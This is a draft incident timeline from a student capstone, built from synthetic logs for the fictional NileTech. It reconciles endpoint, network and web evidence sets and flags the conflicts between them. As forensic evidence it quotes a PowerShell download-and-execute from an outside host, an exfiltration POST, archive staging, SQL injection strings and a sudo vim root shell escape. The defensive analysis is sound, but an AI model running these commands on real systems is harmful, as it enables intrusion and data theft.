# Week 4: Incident Timeline (UTC)

- **Document ID:** `W4_mina_incident-timeline_v1.md`
- **Owner:** Mina (Validation and Evidence Lead)
- **Report heading it feeds:** 6. Timeline (`W4_nada_final-report-assembly_v1.md`)
- **Cross-reviewer:** Nader (pending)
- **Date (UTC):** 2026-12-02
- **Status:** **Draft v1, not final.** The Week 4 web stage (Adam) and network stage (Nader) have no evidence in the repository yet, so those parts are placeholders. Nothing below is estimated or filled in from the scenario.
- **Time standard:** ISO 8601, UTC. Original timestamps are copied as recorded. Where two sources disagree by a second or more, both are shown and none is changed.
- **Synthetic data:** all records are synthetic capstone lab data for fictional NileTech Financial Services.

## 1. How to read this timeline

Every row has one of these evidence labels.

| Label | Meaning |
|---|---|
| **OBSERVED** | A raw log or alert record supports it (one source). The source file and record ID or line are given. |
| **CORROBORATED** | Two or more independent sources record the same event within one second. Sources are listed. |
| **OWNER NOTE** | The text comes from a `Note=` or `Desc:` field written by the log owner. It is an annotation, not a sensor field. |
| **ABSENT** | A stage the scenario describes, but no evidence exists in any file. |
| **PENDING** | Evidence is expected from a named owner and has not arrived. |

The scenario file is context, never evidence. A stage that appears only in the scenario is shown as ABSENT.

## 2. Evidence sources and status

| Set | Date (UTC) | Owner | File | SHA-256 | Status |
|---|---|---|---|---|---|
| A | 2026-12-01 | Mahmoud | `W4_mahmoud_endpoint-sim-events_2026-12-01T1045Z.log` (7 records) | `bcdc76560b66d844e2a487a718674488a04d0519c4b80cbc4a98db6dfa16a5f2` | Received. Matches his evidence notes |
| A | 2026-12-01 | Adam | Web attack stage | none | **PENDING** |
| A | 2026-12-01 | Nader | Network stage and forensic summary | none | **PENDING** |
| B | 2026-11-06 | Mahmoud | `W2_mahmoud_windows-logon-events_2026-11-06T0900Z.log` (6 records) | `91705f2e6ec9124578ac974c7e90f40010e3e3851ac9dd28f7c4244b820964d5` | Received |
| B | 2026-11-06 | Mahmoud | `W2_mahmoud_windows-powershell_2026-11-06T0900Z.log` (4 records) | `657d5aaae0b9aea7cba36f1b8ac825964d26096bbc17429a877420f721afdb63` | Received |
| B | 2026-11-06 | Mahmoud | `W2_mahmoud_windows-process-creation_2026-11-06T0900Z.log` | `f1945cd6c19e56b3c1c78943ef5ec18116907a4ca1efc40a57d48ab1db7adfc5` | **Empty: 3 bytes, a byte-order mark only.** The evidence notes say it holds macro execution, credential dumping, NTDS dumping and archiving. None of that is present |
| B | 2026-11-06 | Nader | `W2_nader_firewall-proxy-exfil_2026-11-06T0900Z.log` (FW-01 to FW-04) | `7bab2e24edc46212e2658f4c5b0831e5b23fadaae3f8f876babf01ea6bf930f7` | Received. Human-readable note, not a raw export |
| B | 2026-11-06 | Nader | `W2_nader_suricata-ids-alerts_2026-11-06T0900Z.json` (IDS-01 to IDS-06) | `d78c2481b4b2a1f381ec1df55876e801dedab76d98461feeff402e3276ed6808` | Received. Text note, not EVE JSON |
| B | 2026-11-06 | Nader | `W2_nader_zeek-conn-flow_2026-11-06T0900Z.log` (NET-01 to NET-09) | `88b6e5565e7ef7fc152cc43610907e74d1626add11f02c602390ca3fe865dd7d` | Received. Normalized note, not native Zeek |
| C | 2026-11-10 | Adam | `SRV-WEB-01_w2-test-01.log` (101 lines, SSH/sudo/cron) | `97641db816798fe71426a613068746f4de4028e689719889bb3d53d0c0744059` | Received. Syslog lines have no year or time zone |
| C | 2026-11-10 | Adam | `SRV-WEB-01_w2-test-02.log` (66 lines, web access, +0000) | `0edc451c4b015991bf826164e701715098931ede6d284dacf9897389c9885a50` | Received |
| W1 | 2026-11-10 | Mahmoud, Nader | Week 1 Sysmon and Suricata records (08:15:22Z to 08:18:40Z) | see `W3_mina_evidence-notes_v1.md` | Used in the Week 3 phishing test bundle |

## 3. The decision the team has to make first (D-1)

The repository holds **three evidence sets on three different dates** for what the scenario calls one attack. They cannot be placed on one clock without changing timestamps, and the report rule is to reconcile, not adjust.

| Set | Date | What it covers | Sources that agree with each other |
|---|---|---|---|
| A | 2026-12-01 | Week 4 endpoint stage on `WS-FIN-01` and `DC-NILE-01` | One (Mahmoud). No network or web sensor yet |
| B | 2026-11-06 | Windows plus network chain from `stage1.ps1` to the 54.8 MB upload | **Four** (PowerShell, firewall, Suricata, Zeek) |
| C | 2026-11-10 | Linux and web events on `SRV-WEB-01` | One (Adam) |

**Proposal for the report:** show Set A as *the* Week 4 incident timeline (section 4), show Set B as the *reference episode with cross-source corroboration* (section 5) and Set C as the Linux/web episode (section 6), and give a stage map (section 7). Each set keeps its own date. Alternative: the team re-stamps one set, which needs the owner's decision and a written note. **Owners to decide: Mahmoud, Nader, Adam, with Nada for the report.**

## 4. Timeline A: Week 4 endpoint simulation (2026-12-01)

Source for every row: `W4_mahmoud_endpoint-sim-events_2026-12-01T1045Z.log`, line = record number. Elapsed time is from the previous attack-chain row.

| ID | Time (UTC) | Host | Observed fields (not the owner's note) | Record | Label | Elapsed |
|---|---|---|---|---|---|---|
| A-01 | 2026-12-01T10:05:12Z | `WS-FIN-01` (10.10.10.15) | `NILETECH\sara.ahmed`; `WINWORD.EXE` > `cmd.exe` > hidden `powershell.exe` running `Invoke-Expression (Get-Content C:\Users\sara.ahmed\Downloads\Q4_Invoice_Macro.txt -Raw)` | W4-EP-01, L1; Sysmon 1 / Security 4688 | OBSERVED | start |
| A-02 | 2026-12-01T10:08:45Z | `WS-FIN-01` | `nltest /domain_trusts; Get-ADUser -Filter {AdminCount -eq 1} \| Select SamAccountName` | W4-EP-02, L2; PowerShell 4104 | OBSERVED | 3 min 33 s |
| A-03 | 2026-12-01T10:15:18Z to 10:15:30Z | `DC-NILE-01` (10.10.20.5) | Three failed type-3 logons (`0xC000006A`) for `NILETECH\admin_backup` from 10.10.10.15 | W4-EP-03, L3; Security 4625 | OBSERVED | 6 min 33 s (to 10:15:18Z) |
| A-04 | 2026-12-01T10:17:04Z | `DC-NILE-01` | Successful type-3 logon for `NILETECH\admin_backup` from 10.10.10.15; `SeDebugPrivilege`, `SeBackupPrivilege` assigned | W4-EP-04, L4; Security 4624 and 4672 | OBSERVED | 1 min 34 s (after 10:15:30Z) |
| A-05 | 2026-12-01T10:30:02Z | `DC-NILE-01` | `NILETECH\svc_backup`, `powershell.exe -File C:\Scripts\backup-nightly.ps1`, parent `svchost.exe -k netsvcs -p -s Schedule`; baseline hash unchanged since 2026-10-27; fired 14 of 14 days at 10:30Z; traffic limited to 10.10.20.0/24. **Benign decoy SIEM-4102. Not part of the attack chain** | W4-EP-05, L5 | OBSERVED | not in chain |
| A-06 | 2026-12-01T10:38:20Z | `WS-FIN-01` | `NILETECH\sara.ahmed`; `7z.exe a C:\Users\Public\fin_q4_staging.7z C:\Finance\Exports\*`; file size 48,234,496 bytes; archive hash not calculated | W4-EP-06, L6; Security 4688 and Sysmon 11 | OBSERVED | 21 min 16 s (after 10:17:04Z) |
| A-07 | 2026-12-01T10:41:15Z | `WS-FIN-01` | `Invoke-RestMethod -Uri https://185.220.101.45:8443/upload -Method Post -InFile C:\Users\Public\fin_q4_staging.7z`; 10.10.10.15 to 185.220.101.45 port 8443; 48,234,496 bytes sent | W4-EP-07, L7; PowerShell 4104 and Sysmon 3 | OBSERVED (endpoint only) | 2 min 55 s |

Total span of the attack chain: **10:05:12Z to 10:41:15Z, 36 min 3 s.**

**Owner notes on these records (annotations, not sensor fields):** EP-01 "simulated phishing payload execution", EP-02 "simulated AD privilege discovery", EP-03 "failed credential attempts from compromised workstation", EP-04 "lateral movement and privileged network logon", EP-06 "local archive staging", EP-07 "suspected large outbound transfer". The words *lateral movement* and *compromised* come from these notes.

**What the timeline does not show (ABSENT or PENDING):**

| Gap | Label | Owner |
|---|---|---|
| Phishing email delivery, sender, headers, recipient list: the parent process is Word, so no mail record explains the file | ABSENT | Project lead / email administrator |
| Content or hash of `Q4_Invoice_Macro.txt` and of `fin_q4_staging.7z` | ABSENT | Mahmoud |
| Network-sensor confirmation of EP-03, EP-04 and EP-07 (firewall, Zeek, Suricata) | PENDING | Nader |
| Web attack stage on `SRV-WEB-01` for 2026-12-01 | PENDING | Adam |
| Persistence, credential dumping, NTDS access: nothing in the records | ABSENT | none |
| Any containment, eradication or recovery action. Mahmoud's notes say none was performed | ABSENT | Adam (plan not yet in the repository) |
| Whether the upload succeeded and what the archive held | ABSENT | Nader |

## 5. Timeline B: corroborated reference episode (2026-11-06)

This is the strongest evidence in the repository: the same events appear in endpoint and network sources.

| ID | Time (UTC) | Event | Sources | Label |
|---|---|---|---|---|
| B-01 | 2026-11-06T08:31:05Z | `10.10.10.15` opens a TCP/80 connection to `185.220.101.45` (HTTP). One second earlier than the other sources below; treated as the same event | NET-01 | OBSERVED |
| B-02 | 2026-11-06T08:31:06Z | `sara.ahmed` runs `IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.45/stage1.ps1')`. Firewall allows GET `/stage1.ps1`, 18,450 bytes in. Suricata "ET MALWARE PowerShell HTTP DownloadString C2 Activity" (High) | PowerShell L1; FW-01; IDS-01; NET-01 | CORROBORATED (4) |
| B-03 | 2026-11-06T08:33:18Z | `Invoke-WebRequest` saves `svchost_update.exe` to `C:\Users\Public\Music\`. Firewall allows GET, 1,420,800 bytes in. Suricata "ET TROJAN Suspicious PE Binary Download" (Critical); its `FileSHA256` is the empty-input hash (placeholder, no file identity) | PowerShell L2; FW-02; IDS-02 | CORROBORATED (3) |
| B-04 | 2026-11-06T08:36:10Z to 08:36:18Z | `10.10.10.15` probes `DC-NILE-01` ports 22 (rejected), 88, 445, 3389, 5985 and `SRV-WEB-01` port 22. Suricata "ET SCAN Rapid Internal TCP Port Scan" at 08:36:15Z lists ports 22, 88, 135, 445, 3389, 5985 (135 has no Zeek record) | NET-02 to NET-07; IDS-03 | CORROBORATED (2) |
| B-05 | 2026-11-06T08:38:00Z | TLS from `10.10.10.15` to `185.220.101.45:443`, SNI `cdn-update-check.net`, field `Interval: 60s`, category C2-Beacon. **One flow record only**; periodic beaconing is not shown | FW-03 | OBSERVED |
| B-06 | 2026-11-06T08:40:50Z | `Invoke-Command` to `DC-NILE-01` with `admin_backup` and a hardcoded password; WinRM session 10.10.10.15 to DC port 5985 | PowerShell L3; NET-08 | CORROBORATED (2) |
| B-07 | 2026-11-06T08:42:05Z and 08:42:08Z | Two failed type-3 logons (`0xC000006A`) for `admin_backup` on `DC-NILE-01` from 10.10.10.15. The DC log has no 4624 for the 08:40:50Z WinRM session | Logon LINE-02, LINE-03 | OBSERVED |
| B-08 | 2026-11-06T08:43:12Z | Successful NTLM type-3 logon for `admin_backup` on `DC-NILE-01`; special privileges `SeDebug`, `SeBackup`, `SeTakeOwnership` assigned; SMB/NTLM session 10.10.10.15 to DC port 445. The log's `Desc` says "stolen hash" (owner note) | Logon LINE-04, LINE-05; NET-09 | CORROBORATED (2) |
| B-09 | 2026-11-06T08:44:10Z | Suricata "Potential SSH Brute Force": source 10.10.10.15 to `SRV-WEB-01:22`, 15 failed logins in 10 s, user `dev_admin` | IDS-04 | OBSERVED |
| B-10 | 2026-11-06T08:44:25Z | Suricata "SSH Brute Force Successful Login After Multiple Failures": source **10.10.20.5** (`DC-NILE-01`) to `SRV-WEB-01:22`, user `dev_admin`. **The source differs from B-09**, so the two alerts cannot be called one sequence | IDS-05 | OBSERVED, conflict C-4 |
| B-11 | 2026-11-06T08:48:12Z | `Invoke-RestMethod` POST of `C:\Users\Public\fin_records_exfil.7z` to `https://185.220.101.45:8443/upload`. Firewall allows POST, 54,829,100 bytes out, 450 in. Suricata "ET POLICY Large Outbound HTTPS POST to Unrecognized IP on Non-Standard Port" (Critical). Archive contents never inspected: **suspected exfiltration** | PowerShell L4; FW-04; IDS-06 | CORROBORATED (3) |
| B-12 | 2026-11-06T08:50:30Z | Logoff of `admin_backup` on `DC-NILE-01` | Logon LINE-06 | OBSERVED |

Elapsed from B-02 to B-11: **17 min 6 s.** Also from the Windows logon file: `LINE-01` at 2026-11-06T08:15:10Z is a normal interactive logon of `sara.ahmed` on `WS-FIN-01` (OBSERVED, not part of the chain).

**ABSENT in set B (all the process-creation stages):** macro document execution, encoded PowerShell parent chain, credential dumping, NTDS dumping, archive creation. The file that should hold them is empty.

## 6. Timeline C: Linux and web events on `SRV-WEB-01` (2026-11-10)

Syslog lines carry no year or time zone ("Nov 10"). The web log is dated `10/Nov/2026` with `+0000`. **The year 2026 and UTC are assumed for the syslog lines and must be confirmed by Adam.**

| ID | Time (UTC) | Event | Source | Label |
|---|---|---|---|---|
| C-01 | 2026-11-10T10:18:40Z | `203.0.113.88` requests `/` with user agent Nikto/2.1.6 (200); the scan continues with 404 responses | web log (test-02) L28, L29 | OBSERVED |
| C-02 | 2026-11-10T10:19:52Z | `203.0.113.88` (curl) requests `products.php?id=1' OR '1'='1`; 200, 18,432 bytes | web log (test-02) L39 | OBSERVED |
| C-03 | 2026-11-10T10:20:07Z | `203.0.113.88` (curl) sends `UNION SELECT username,password FROM users--`; 500, 583 bytes | web log (test-02) L40 | OBSERVED |
| C-04 | 2026-11-10T10:21:05Z to 10:21:32Z | Six failed SSH passwords from `203.0.113.88` (root three, invalid user admin one, `dev_admin` two); no accepted login from this address | syslog (test-01) L49 to L65 | OBSERVED |
| C-05 | 2026-11-10T11:42:31Z | `dev_admin` accepted by **password** from `10.10.10.15` (session 24) | syslog (test-01) L79 to L81 | OBSERVED |
| C-06 | 2026-11-10T11:43:02Z | `dev_admin` runs `sudo` with `COMMAND=list` | syslog (test-01) L82 | OBSERVED |
| C-07 | 2026-11-10T11:44:15Z | `sudo /usr/bin/vim -c :!/bin/sh`; root session opened by `dev_admin` | syslog (test-01) L83, L84 | OBSERVED |
| C-08 | 2026-11-10T11:52:36Z | Root `sudo` session closed | syslog (test-01) L85 | OBSERVED |
| C-09 | 2026-11-10T11:53:12Z | `dev_admin` session 24 from 10.10.10.15 closed | syslog (test-01) L86 to L89 | OBSERVED |

The earlier `dev_admin` login at 09:05:12Z came from `10.10.10.30` by public key and is routine (L16). The Linux raw logs for the hidden archive and the outbound upload that Adam's alert set describes are **not in the repository**; those events are not shown here.

## 7. Stage map across the sets

OBS = observed in one source, COR = corroborated by two or more, none = no evidence.

| Stage | A (12-01) | B (11-06) | C (11-10) | Week 1 reference (11-10) |
|---|---|---|---|---|
| Phishing delivery | none | none | n/a | none (email not evidenced) |
| Execution of the lure | A-01 OBS | B-02 COR | n/a | `mshta.exe` from `OUTLOOK.EXE` 08:15:22Z, OBS |
| Staging and C2 download | none | B-02, B-03 COR; B-05 OBS | n/a | mshta to `203.0.113.88` 08:16:05Z, OBS |
| Discovery | A-02 OBS | B-04 COR | C-01 to C-03 OBS (web scan) | none |
| Credential access | A-03 OBS (3 failures) | B-07 OBS; PowerShell hardcoded credential | C-04 OBS (failed SSH) | none |
| Credential dumping, NTDS | none | none (file empty) | none | none |
| Lateral movement (Windows) | A-04 OBS | B-06, B-08 COR | n/a | none |
| Lateral movement (SSH) | none | B-09, B-10 OBS (conflict) | C-05 to C-07 OBS | none |
| Collection and staging | A-06 OBS | name only, in B-11 | none in raw | none |
| Exfiltration | A-07 OBS (endpoint only) | B-11 COR | none in raw | none |
| Persistence | none | none | none | none (scenario only) |
| Containment, eradication, recovery performed | none | none | none | none |

## 8. Conflicts and open items

| ID | Conflict or gap | Where | Proposed resolution | Owner |
|---|---|---|---|---|
| C-1 | Three dates for one scenario (11-06, 11-10, 12-01) | sets A, B, C | Decision D-1 in section 3 | Mahmoud, Nader, Adam, Nada |
| C-2 | Attacker infrastructure differs: the scenario names `198.51.100.45` (phishing and C2) and `203.0.113.88` (scan and exfiltration); set B and set A send the Windows exfiltration to `185.220.101.45`, which is in no scenario list; Week 1 shows mshta calling `203.0.113.88`; B-05 has SNI `cdn-update-check.net` (the scenario's `203.0.113.88` domain) on a flow to `185.220.101.45` | scenario, A, B, W1 | Either update the scenario IOC table or record that the actor used several hosts. Answer Key v2.0 item 4 is the same issue | Mahmoud, Nader |
| C-3 | The SHA-256 `e3b0c442...b855` is the hash of empty input. It appears in the Week 1 Sysmon record and in IDS-02. It identifies no file | W1, B-03 | Replace with a calculated hash of a test file | Mahmoud, Nader |
| C-4 | B-09 and B-10 have different source IPs (10.10.10.15 and 10.10.20.5) while the Suricata signature implies one brute-force-then-success sequence. Adam's log shows no success from the brute-force source `203.0.113.88` and a password logon from 10.10.10.15 at 11:42:31Z on another date | B, C | Keep the alerts separate; Nader checks the raw Suricata record | Nader, Adam |
| C-5 | Process-creation file for set B is empty although the manifest lists four stages in it | B | Re-export the file or remove the claim from the manifest | Mahmoud |
| C-6 | B-05 is described as beaconing with a 60 s interval but only one flow record exists | B | Add the repeated flows or call it "single TLS flow" | Nader |
| C-7 | IDS-03 lists port 135 but Zeek has no port-135 record; the DC log has no 4624 for the 08:40:50Z WinRM session | B | Check whether the evidence slice is incomplete | Nader, Mahmoud |
| C-8 | Syslog lines have no year or time zone | C | Adam confirms 2026 and UTC | Adam |
| C-9 | Two archive sizes: 54,829,100 bytes (`fin_records_exfil.7z`, set B) and 48,234,496 bytes (`fin_q4_staging.7z`, set A). Different files, not a conflict, but the report must not mix them | A, B | Quote each with its own set | Nada |
| C-10 | Week 4 web and network stages, containment actions and forensic hashes not yet delivered | A | Insert rows A-08 and later as they arrive | Adam, Nader |

## 9. Placeholder rows to fill as evidence arrives

| ID | Time (UTC) | Stage | Source file | Record | Label | Owner |
|---|---|---|---|---|---|---|
| A-08 | `[pending]` | Web attack stage on `SRV-WEB-01` | `[pending]` | `[pending]` | PENDING | Adam |
| A-09 | `[pending]` | Network confirmation of EP-03, EP-04, EP-07 | `[pending]` | `[pending]` | PENDING | Nader |
| A-10 | `[pending]` | Containment actions (state: performed / proposed / not performed) | `[pending]` | `[pending]` | PENDING | Adam |
| A-11 | `[pending]` | Hashes of `Q4_Invoice_Macro.txt` and `fin_q4_staging.7z` | `[pending]` | `[pending]` | PENDING | Mahmoud |

## 10. Checks performed

- Every timestamp in sections 4 to 6 was compared by script with the raw evidence files listed in section 2. The result is recorded in `W4_mina_evidence-notes_v1.md`.
- Elapsed times in section 4 and section 5 are calculated from those timestamps, not typed from memory.
- Events were not sorted across sets, and no timestamp was shifted.
- No AI output was used to build this timeline. AI drafts were audited separately (`W4_mina_ai-accuracy-statistics_v1.md`).

## 11. Sign-off

| Item | Name | Date (UTC) | Status |
|---|---|---|---|
| Author | Mina | | `[to sign]` |
| Cross-review | Nader | | `[pending]` |
